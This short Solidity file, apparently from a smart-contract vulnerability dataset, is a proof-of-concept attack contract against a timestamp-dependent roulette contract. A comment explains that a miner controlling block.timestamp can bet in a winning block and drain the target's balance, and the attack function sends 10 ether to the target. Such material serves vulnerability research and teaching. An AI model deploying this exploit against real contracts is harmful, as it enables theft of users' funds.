pragma solidity ^0.4.24;

import "../dataset/time_manipulation/roulette.sol";

contract RouletteAttack {
    Roulette public target;

    constructor(address _target) public payable {
        target = Roulette(_target);
    }

    // Exploit: a miner/attacker who controls block.timestamp simply
    // places a bet in a block whose timestamp is a multiple of 15,
    // guaranteeing a win and draining the whole contract balance.
    function attack() public {
        require(address(target).call.value(10 ether)());
    }

    // receive the winnings
    function () public payable {}

    function balanceOf() public view returns (uint) {
        return address(this).balance;
    }
}
